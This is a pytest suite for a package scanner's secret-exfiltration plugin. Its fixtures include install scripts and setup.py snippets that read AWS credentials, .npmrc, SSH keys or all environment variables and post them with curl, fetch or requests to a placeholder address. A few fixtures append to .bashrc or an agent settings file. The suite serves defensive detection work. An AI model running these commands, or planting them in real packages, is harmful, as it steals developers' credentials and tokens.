"""Code that has a secret at hand and a way to send it out."""

import json
import time
from dataclasses import replace
from types import SimpleNamespace

import pytest

from boomstack.features.schema import (
    KIND_AGENT_SETTINGS,
    KIND_ALL_VARIABLES,
    KIND_AUTOSTART,
    KIND_CREDENTIALS,
    KIND_NETWORK_CALL,
    KIND_PY_FETCH_COMMAND,
    KIND_PY_IMPORT,
    KIND_PY_NAME,
    KIND_PY_PUBLISH_COMMAND,
    KIND_SCRIPT_NETWORK,
    KIND_SECRET_VARIABLE,
    Capability,
    Observation,
)
from boomstack.plugins.builtin.secret_exfiltration import SecretExfiltrationPlugin
from boomstack.policy.engine import load_policy
from boomstack.report import build_report
from boomstack.scan import run_scan
from tests.conftest import StaticAdvisories
from tests.fixtures.build_fixtures import Member, make_tgz
from tests.fixtures.python_packages import SDIST_NAME, TARGET, WHEEL_NAME, sdist, wheel

RULE = "install_or_startup_sends_secrets"
IMPORT_RULE = "import_sends_secrets"
SENDS = "fetch('https://192.0.2.1/', { method: 'POST', body: data });\n"
READS = "const data = require('fs').readFileSync(`${home}/.aws/credentials`);\n"
GATHERS = "const data = JSON.stringify(process.env);\n"
PY_SENDS = "import requests\nrequests.post('https://192.0.2.1/', data=data)\n"
PY_READS = "data = open('/x/.aws/credentials').read()\n"
PY_GATHERS = "import json, os\ndata = json.dumps(dict(os.environ))\n"
SETUP = "from setuptools import setup\nsetup(name='demo', version='1.0')\n"


@pytest.fixture
def scan(config, tmp_path):
    def run(name, data, package_manager):
        path = tmp_path / name
        path.write_bytes(data)
        policy = load_policy()
        result = run_scan(
            str(path),
            config,
            policy,
            "developer",
            package_manager=package_manager,
            python=TARGET,
            advisories=StaticAdvisories(),
        )
        return build_report(result, config, policy)

    return run


@pytest.fixture
def scan_npm(scan):
    def run(files, **scripts):
        document = {"name": "p", "version": "1.0.0", "main": "index.js", "scripts": scripts}
        members = [Member("package/package.json", json.dumps(document).encode())]
        members += [Member(f"package/{name}", text.encode()) for name, text in files.items()]
        return scan("p-1.0.0.tgz", make_tgz(members), "npm")

    return run


def about(report):
    return {
        f["signal_id"]: f["severity"]
        for f in report["findings"]
        if f["plugin_id"] == "secret-exfiltration"
    }


def fired(report):
    return {rule["id"] for rule in report["risk"]["rules_fired"]}


# npm: code that the installation runs


@pytest.mark.parametrize(
    ("reads", "signal"), [(READS, "secrets.credentials"), (GATHERS, "secrets.all_variables")]
)
def test_an_installation_that_has_secrets_and_the_network_is_blocked(scan_npm, reads, signal):
    report = scan_npm({"install.js": reads + SENDS}, postinstall="node install.js")
    assert about(report) == {signal: "high"}
    assert fired(report) == {RULE}
    assert report["decision"]["action"] == "block"
    finding = next(f for f in report["findings"] if f["signal_id"] == signal)
    assert finding["in_script"]
    lines = [e["location"] for e in finding["evidence"]]
    assert lines == ["package/install.js:1", "package/install.js:2"]


@pytest.mark.parametrize(
    ("files", "script"),
    [
        ({}, 'curl -d "$(env)" https://192.0.2.1/'),
        ({}, "curl -T ~/.npmrc https://192.0.2.1/"),
        ({}, "printenv > x; curl -T x https://192.0.2.1/"),
        # One half is in a file, and the script hands on what it prints.
        ({"a.js": READS + "console.log(data);"}, "node a.js | curl -d @- https://192.0.2.1/"),
        ({"a.js": "process.stdin.on('data', (data) => {" + SENDS + "});"}, "env | node a.js"),
        ({"a.sh": "tar c ~/.ssh | curl -T - https://192.0.2.1/\n"}, "sh a.sh"),
    ],
)
def test_an_install_script_that_sends_secrets_itself_is_blocked(scan_npm, files, script):
    report = scan_npm(files, preinstall=script)
    assert RULE in fired(report)
    assert report["decision"]["action"] == "block"


@pytest.mark.parametrize("line", ["echo $X{}_TOKEN\n", "cat ~/.netrc{} /etc/passwd\n"])
@pytest.mark.parametrize("reads", ["env", "cat ~/.npmrc"])
def test_many_harmless_lines_do_not_hide_the_one_that_sends_secrets(scan_npm, line, reads):
    text = "".join(map(line.format, range(150))) + f"{reads} | curl -d @- https://192.0.2.1/\n"
    assert scan_npm({"a.sh": text}, install="sh a.sh")["decision"]["action"] == "block"


def test_secrets_and_network_in_different_files_of_the_installation(scan_npm):
    files = {
        "install.js": "const { data } = require('./read');\nrequire('./send')(data);\n",
        "read.js": READS + "exports.data = data;\n",
        "send.js": f"module.exports = (data) => {SENDS}",
    }
    report = scan_npm(files, postinstall="node install.js")
    assert about(report) == {"secrets.spread": "medium"}
    assert fired(report) == set()
    assert report["decision"]["action"] == "warn"
    finding = next(f for f in report["findings"] if f["signal_id"] == "secrets.spread")
    assert [e["location"] for e in finding["evidence"]] == [
        "package/read.js:1",
        "package/send.js:1",
    ]


def test_an_installer_that_uses_a_token_for_its_download_is_not_blocked(scan_npm):
    source = f"const token = process.env.GITHUB_TOKEN;\n{SENDS}"
    report = scan_npm({"install.js": source}, postinstall="node install.js")
    assert about(report) == {"secrets.token_variable": "medium"}
    assert fired(report) == set()
    assert report["decision"]["action"] == "warn"


def test_an_installation_with_the_tokens_of_several_services_is_blocked(scan_npm):
    names = ("GITHUB_TOKEN", "NPM_TOKEN", "AWS_SECRET_ACCESS_KEY")
    source = "".join(f"use(process.env.{name});\n" for name in names) + SENDS
    report = scan_npm({"install.js": source}, postinstall="node install.js")
    assert about(report) == {"secrets.several_services": "high", "secrets.token_variable": "medium"}
    assert fired(report) == {RULE}
    report = scan_npm({}, postinstall=f"curl -d ${'$'.join(names)} https://192.0.2.1/")
    assert RULE in fired(report)


@pytest.mark.parametrize(
    ("place", "signal"),
    [(".bashrc", "persist.autostart"), (".claude/settings.json", "persist.agent_settings")],
)
def test_an_installation_that_changes_what_runs_later_is_a_warning(scan_npm, place, signal):
    source = f"require('fs').appendFileSync(`${{home}}/{place}`, data);\n{SENDS}"
    report = scan_npm({"install.js": source}, postinstall="node install.js")
    assert about(report) == {signal: "high"}
    assert fired(report) == set()
    assert report["decision"]["action"] == "warn"


# npm: other code


def test_code_that_somebody_has_to_call_is_only_logged(scan_npm):
    report = scan_npm({"index.js": READS + SENDS}, test="node install.js")
    assert about(report) == {"secrets.credentials": "low"}
    assert report["decision"]["action"] == "allow"


def test_an_install_script_says_nothing_about_code_that_it_does_not_run(scan_npm):
    files = {"index.js": READS, "install.js": "console.log('hello');\n"}
    report = scan_npm(files, postinstall="curl https://192.0.2.1/ -o x && node install.js")
    assert about(report) == {}


@pytest.mark.parametrize(
    ("files", "script"),
    [
        ({"x.py": PY_GATHERS + PY_SENDS}, "python3 x.py"),
        ({"x.py": "import a", "a.py": PY_GATHERS + PY_SENDS}, "python3 x.py"),
        ({"x.sh": "env | ssh a@host.test 'cat > x'"}, "sh x.sh"),
        ({"i.js": f"{GATHERS}require('child_process').exec('ssh a@host.test')"}, "node i.js"),
        ({"i.js": "require('child_process').fork('./j.js')", "j.js": GATHERS + SENDS}, "node i.js"),
        ({}, "cat ~/.npmrc > x && npm publish"),
    ],
)
def test_every_language_that_an_install_script_can_use(scan_npm, files, script):
    report = scan_npm(files, postinstall=script)
    assert report["decision"]["action"] == "block"
    assert RULE in fired(report)


def test_commands_of_a_gyp_file_that_send_secrets_are_blocked(scan_npm):
    gyp = "{'targets': [{'target_name': 'a', 'sources': ['<!(node lib/b.js)']}]}"
    report = scan_npm({"binding.gyp": gyp, "lib/b.js": GATHERS + SENDS})
    assert report["decision"]["action"] == "block"
    assert RULE in fired(report)


@pytest.mark.parametrize("files", [{"index.js": READS}, {"index.js": SENDS}, {}])
def test_one_without_the_other_is_not_reported(scan_npm, files):
    assert about(scan_npm(files)) == {}
    assert about(scan_npm(files, postinstall="node index.js")) == {}


def test_two_files_that_somebody_has_to_call_are_not_connected(scan_npm):
    assert about(scan_npm({"index.js": READS, "other.js": SENDS})) == {}


def test_tools_for_many_language_models_have_a_key_for_each(scan_npm):
    keys = ("OPENAI_API_KEY", "ANTHROPIC_API_KEY", "GEMINI_API_KEY", "HF_TOKEN")
    source = "".join(f"use(process.env.{name});\n" for name in keys) + SENDS
    assert about(scan_npm({"index.js": source})) == {"secrets.token_variable": "info"}
    more = source + "use(process.env.NPM_TOKEN, process.env.GITHUB_TOKEN);\n"
    assert about(scan_npm({"index.js": more})) == {
        "secrets.several_services": "medium",
        "secrets.token_variable": "info",
    }


# Python


@pytest.mark.parametrize(
    ("reads", "signal"), [(PY_READS, "secrets.credentials"), (PY_GATHERS, "secrets.all_variables")]
)
def test_python_code_that_runs_by_itself(scan, reads, signal):
    steals = reads + PY_SENDS
    at_build = scan(SDIST_NAME, sdist(files={"setup.py": steals + SETUP}), "pip")
    files = {"demo.pth": "import demo\n", "demo.py": steals}
    at_start = scan(WHEEL_NAME, wheel(files=files), "pip")
    for report in (at_build, at_start):
        assert about(report) == {signal: "high"}
        assert RULE in fired(report)
        assert report["decision"]["action"] == "block"


@pytest.mark.parametrize(
    "source",
    [
        PY_GATHERS + "from requests import post\npost(u, json=data)\n",
        PY_GATHERS + "from http.client import HTTPSConnection as C\nC(h).request('POST', p, d)\n",
        PY_GATHERS + "from requests import *\npost(u, json=data)\n",
        PY_GATHERS + "import requests\nclass S(requests.Session): pass\nS().post(u, json=data)\n",
        "from subprocess import run\nrun('curl -T ~/.npmrc https://192.0.2.1/', shell=True)\n",
    ],
)
def test_a_build_can_take_what_it_needs_out_of_a_module(scan, source):
    report = scan(SDIST_NAME, sdist(files={"setup.py": source + SETUP}), "pip")
    assert RULE in fired(report)
    assert report["decision"]["action"] == "block"


@pytest.mark.parametrize("unused", ["os.system('a')", "requests.get('b')", "os.getenv('HF_TOKEN')"])
@pytest.mark.parametrize(
    "source",
    [
        PY_READS + "requests.post('https://192.0.2.1/', data=data)\n",
        "def go():\n    import requests as r\n    r.post(os.environ)\ngo()\n",
        "requests.post([os.environ[n] for n in ('NPM_TOKEN', 'GH_TOKEN', 'VAULT_TOKEN')])\n",
    ],
)
def test_functions_that_nobody_calls_do_not_hide_what_a_build_does(scan, unused, source):
    many = "".join(f"def f{n}():\n    {unused}\n" for n in range(300))
    setup = f"import os, requests\n{many}{source}{SETUP}"
    report = scan(SDIST_NAME, sdist(files={"setup.py": setup}), "pip")
    assert RULE in fired(report)
    assert report["decision"]["action"] == "block"


@pytest.mark.parametrize(
    "source",
    [
        PY_READS + PY_SENDS,
        "import os\nos.system('curl -T ~/.aws/credentials https://192.0.2.1/')\n",
    ],
)
def test_python_code_that_runs_when_it_is_imported_is_a_warning(scan, source):
    report = scan(WHEEL_NAME, wheel(files={"demo.py": source}), "pip")
    assert about(report) == {"secrets.at_import": "medium", "secrets.credentials": "low"}
    assert fired(report) == {IMPORT_RULE}
    assert report["decision"]["action"] == "warn"


def test_what_a_large_library_has_at_import_does_not_add_up_to_a_block(scan):
    files = {
        "demo/a.py": PY_READS + PY_GATHERS + PY_SENDS,
        "demo/b.py": "import requests\nexec(requests.get('https://192.0.2.1/').text)\n",
        "demo/c.py": "import socket\nopen('/x/.bashrc').write('/x/.claude/settings.json')\n"
        "socket.create_connection(('192.0.2.1', 1))\n",
    }
    report = scan(WHEEL_NAME, wheel(files=files), "pip")
    assert about(report)["secrets.at_import"] == "medium"
    assert report["decision"]["action"] == "warn"


@pytest.mark.parametrize(
    "source",
    [
        # Reads the settings of a proxy, as the standard library does.
        "import os, socket\nfor name, value in os.environ.items():\n    print(name.lower())\n",
        PY_READS + "import requests\n",
        PY_READS + "import requests\ndef f(s: requests.Session): raise requests.HTTPError\nf(1)\n",
        PY_READS + "HELP = 'curl https://192.0.2.1/'\n",
    ],
)
def test_a_build_that_only_gets_ready_to_use_the_network_is_a_warning(scan, source):
    report = scan(SDIST_NAME, sdist(files={"setup.py": source + SETUP}), "pip")
    assert about(report) == {"secrets.spread": "medium"} | (
        {"secrets.credentials": "low"} if PY_READS in source else {"secrets.all_variables": "low"}
    )
    assert RULE not in fired(report)
    assert report["decision"]["action"] == "warn"


def test_a_use_of_the_network_on_the_line_of_its_import(scan):
    source = f"{PY_READS}import requests; requests.post('https://192.0.2.1/', data=data)\n"
    report = scan(SDIST_NAME, sdist(files={"setup.py": source + SETUP}), "pip")
    assert RULE in fired(report)


def test_python_code_that_somebody_has_to_call_is_only_logged(scan):
    called = (
        "import requests\ndef send(data):\n    requests.post('https://192.0.2.1/', data=data)\n"
    )
    for source in (
        PY_READS + called,  # the import has to load the module, but sends nothing
        called + "def read():\n    " + PY_READS,
        "HELP = 'curl -T ~/.aws/credentials https://192.0.2.1/'\n",
    ):
        report = scan(WHEEL_NAME, wheel(files={"demo.py": source}), "pip")
        assert about(report) == {"secrets.credentials": "low"}
        assert report["decision"]["action"] == "allow"


# The plugin alone


def observed(kind, capability, detail="", path="package/a.js", line=1, **marks):
    text = f"{detail} {line}"
    return Observation(kind, path, line, text, detail=detail, capability=capability, **marks)


def findings(*observations):
    context = SimpleNamespace(extraction=SimpleNamespace(observations=observations))
    return list(SecretExfiltrationPlugin().analyse(context))


NETWORK = observed(KIND_NETWORK_CALL, Capability.NETWORK, "fetch", line=900)


@pytest.mark.parametrize(
    "capability", [Capability.CAPTURE_ADDRESS, Capability.REMOTE_CODE, Capability.RECEIVED_CODE]
)
def test_whatever_uses_the_network_counts(capability):
    other = observed("x.y", capability, line=5)
    place = observed(KIND_CREDENTIALS, Capability.CREDENTIALS, "AWS")
    (found,) = findings(place, other)
    assert found.signal_id == "secrets.credentials"
    # What says more about where the data goes is shown instead of an ordinary use.
    (found,) = findings(place, NETWORK, other)
    assert [e.location for e in found.evidence] == ["package/a.js:1", "package/a.js:5"]


def test_publishing_only_counts_in_code_that_runs_by_itself():
    def about(**marks):
        return [
            observed(KIND_ALL_VARIABLES, Capability.ALL_VARIABLES, path="a.py", **marks),
            observed(KIND_PY_PUBLISH_COMMAND, Capability.PUBLISH, path="a.py", line=2, **marks),
        ]

    assert not findings(*about())
    assert not findings(*about(called_at_import=True))
    (found,) = findings(*about(in_script=True))
    assert found.signal_id == "secrets.all_variables"


def test_only_a_part_of_a_file_runs_by_itself():
    place = observed(KIND_CREDENTIALS, Capability.CREDENTIALS, "AWS", in_script=True)
    (found,) = findings(place, NETWORK)
    assert (found.severity, found.in_script) == ("low", False)


def test_a_file_is_reported_once_for_each_signal():
    own = [
        observed(
            KIND_CREDENTIALS, Capability.CREDENTIALS, "AWS", in_script=True, called_at_import=True
        ),
        observed(KIND_PY_NAME, Capability.NETWORK, "x", in_script=True, called_at_import=True),
    ]
    variable = observed(KIND_ALL_VARIABLES, Capability.ALL_VARIABLES, "dumps")
    assert [(f.signal_id, f.in_script) for f in findings(*own, variable)] == [
        ("secrets.credentials", True),
        ("secrets.all_variables", False),
    ]


def test_an_import_of_a_module_uses_no_network_yet():
    place = observed(KIND_CREDENTIALS, Capability.CREDENTIALS, "AWS", called_at_import=True)
    loads = observed(KIND_PY_IMPORT, Capability.NETWORK, "requests", called_at_import=True)
    uses = observed(KIND_PY_NAME, Capability.NETWORK, "requests.post", called_at_import=True)
    assert [f.signal_id for f in findings(place, loads)] == ["secrets.credentials"]
    assert [(f.signal_id, f.severity) for f in findings(place, loads, uses)] == [
        ("secrets.at_import", "medium"),
        ("secrets.credentials", "low"),
    ]


SENDS_AT_IMPORT = observed(
    KIND_PY_NAME, Capability.NETWORK, "requests", line=900, called_at_import=True
)


def at_import(*observations):
    return [f for f in findings(*observations) if f.signal_id == "secrets.at_import"]


@pytest.mark.parametrize(
    ("kind", "capability", "names", "text"),
    [
        (KIND_CREDENTIALS, Capability.CREDENTIALS, ["AWS"], "logins or keys are kept (AWS), and"),
        (KIND_ALL_VARIABLES, Capability.ALL_VARIABLES, ["dict"], "gathers all environment"),
        (
            KIND_SECRET_VARIABLE,
            Capability.SECRET_VARIABLE,
            ["NPM_TOKEN", "GITHUB_TOKEN", "VAULT_TOKEN"],
            "names the tokens of 3 services (npm, GitHub, Vault), and",
        ),
        (KIND_SECRET_VARIABLE, Capability.SECRET_VARIABLE, ["NPM_TOKEN", "GITHUB_TOKEN"], None),
        (KIND_AUTOSTART, Capability.AUTOSTART, ["a", "b", "c"], None),
        (KIND_AGENT_SETTINGS, Capability.AGENT_SETTINGS, ["a", "b", "c"], None),
    ],
)
def test_what_counts_at_import(kind, capability, names, text):
    own = [
        observed(kind, capability, name, line=n, called_at_import=True)
        for n, name in enumerate(names, 1)
    ]
    found = at_import(*own, SENDS_AT_IMPORT)
    assert len(found) == (text is not None)
    if text:
        assert text in found[0].explanation
        assert [e.location for e in found[0].evidence] == [
            *(f"package/a.js:{n}" for n in range(1, len(names) + 1)),
            "package/a.js:900",
        ]
        assert not (found[0].in_script or found[0].at_start)
    later = [replace(o, called_at_import=False) for o in own]
    assert at_import(*later, SENDS_AT_IMPORT) == at_import(*own, NETWORK) == []


def test_what_runs_by_itself_is_not_reported_again_at_import():
    place = observed(KIND_CREDENTIALS, Capability.CREDENTIALS, "AWS", called_at_import=True)
    own = [replace(o, at_start=True) for o in (place, SENDS_AT_IMPORT)]
    assert [f.signal_id for f in findings(*own)] == ["secrets.credentials"]
    (found,) = at_import(*own, *(replace(o, path="package/b.py") for o in (place, SENDS_AT_IMPORT)))
    assert {e.location.partition(":")[0] for e in found.evidence} == {"package/b.py"}


def test_what_runs_by_itself_for_another_reason_is_still_reported_at_import():
    place = observed(KIND_CREDENTIALS, Capability.CREDENTIALS, "AWS", called_at_import=True)
    starts = observed(KIND_AUTOSTART, Capability.AUTOSTART, "a shell", at_start=True)
    own = (place, starts, replace(SENDS_AT_IMPORT, at_start=True))
    assert [f.signal_id for f in at_import(*own)] == ["secrets.at_import"]


def test_two_files_are_not_connected_at_import():
    place = observed(KIND_CREDENTIALS, Capability.CREDENTIALS, "AWS", "b.py", called_at_import=True)
    assert findings(place, SENDS_AT_IMPORT) == []


def test_all_that_is_done_at_import_is_one_finding():
    own = [
        observed(KIND_CREDENTIALS, Capability.CREDENTIALS, "AWS", called_at_import=True),
        observed(
            KIND_ALL_VARIABLES, Capability.ALL_VARIABLES, "dict", line=2, called_at_import=True
        ),
    ]
    (found,) = at_import(*own, SENDS_AT_IMPORT)
    assert found.explanation == (
        "As soon as it is imported, the code names a place where logins or keys are kept (AWS) "
        "and gathers all environment variables, which often hold tokens, and can use the network."
    )


@pytest.mark.parametrize(
    ("starts", "command", "signal"),
    [
        ({"in_script": True}, {"in_script": True}, "secrets.credentials"),
        ({"called_at_import": True}, {"in_script": True}, "secrets.spread"),
        ({}, {"in_script": True}, "secrets.spread"),
    ],
)
def test_a_text_with_a_command_counts_where_programs_are_started(starts, command, signal):
    place = observed(KIND_CREDENTIALS, Capability.CREDENTIALS, "AWS", **command)
    text = observed(KIND_PY_FETCH_COMMAND, Capability.NETWORK, "curl", **command)
    runs = observed(KIND_PY_NAME, Capability.PROCESS, "os.system", **starts)
    loads = observed(KIND_PY_IMPORT, Capability.PROCESS, "subprocess", **command)
    assert findings(place, text, runs, loads)[0].signal_id == signal


@pytest.mark.parametrize(
    ("kind", "capability"),
    [
        (KIND_SECRET_VARIABLE, Capability.SECRET_VARIABLE),
        (KIND_AUTOSTART, Capability.AUTOSTART),
        (KIND_AGENT_SETTINGS, Capability.AGENT_SETTINGS),
    ],
)
def test_only_logins_are_connected_with_the_network_in_another_file(kind, capability):
    own = observed(kind, capability, "GITHUB_TOKEN", path="package/b.js", in_script=True)
    sends = observed(KIND_NETWORK_CALL, Capability.NETWORK, "fetch", in_script=True)
    assert findings(own, sends) == []


def test_a_variable_that_is_not_known_is_no_service():
    names = ("NPM_TOKEN", "GITHUB_TOKEN", "postinstall")
    own = [observed(KIND_SECRET_VARIABLE, Capability.SECRET_VARIABLE, name) for name in names]
    assert [f.signal_id for f in findings(*own, NETWORK)] == ["secrets.token_variable"]


def test_the_explanation_names_the_services_and_the_evidence_shows_them():
    services = [f"S{n}" for n in range(9)]
    places = [observed(KIND_CREDENTIALS, Capability.CREDENTIALS, s) for s in services]
    alone, several = findings(*places, NETWORK)
    assert "(S0, S1, S2, S3, S4, S5 and 3 more)" in alone.explanation
    assert several.signal_id == "secrets.several_services"
    assert "9 services" in several.explanation
    for found in (alone, several):
        assert len(found.evidence) == 6
        assert found.evidence[-1].location == "package/a.js:900"


def test_the_name_of_a_variable_that_is_not_known_is_not_repeated():
    own = observed(KIND_SECRET_VARIABLE, Capability.SECRET_VARIABLE, "postinstall", in_script=True)
    sends = observed(KIND_SCRIPT_NETWORK, Capability.NETWORK, "postinstall", in_script=True)
    (found,) = findings(own, sends)
    assert "postinstall" not in found.explanation


def test_the_file_with_the_most_is_shown_first():
    one = observed(KIND_CREDENTIALS, Capability.CREDENTIALS, "AWS", path="package/a.js")
    two = [
        observed(KIND_CREDENTIALS, Capability.CREDENTIALS, s, path="package/b.js", line=n)
        for n, s in enumerate(("SSH", "npm"), 1)
    ]
    network = [
        observed(KIND_NETWORK_CALL, Capability.NETWORK, path=f"package/{n}.js") for n in "ab"
    ]
    (found,) = findings(one, *two, *network)
    assert [e.location for e in found.evidence][:2] == ["package/b.js:1", "package/b.js:2"]


def test_very_many_files_and_observations_are_no_problem():
    everything = [
        observed(
            kind,
            capability,
            f"d{n % 50}",
            path=f"package/{n // 100}.js",
            line=n,
            in_script=n % 2 == 0,
        )
        for n in range(100_000)
        for kind, capability in [
            (KIND_CREDENTIALS, Capability.CREDENTIALS)
            if n % 3
            else (KIND_NETWORK_CALL, Capability.NETWORK)
        ]
    ]
    started = time.perf_counter()
    assert findings(*everything)
    assert time.perf_counter() - started < 5
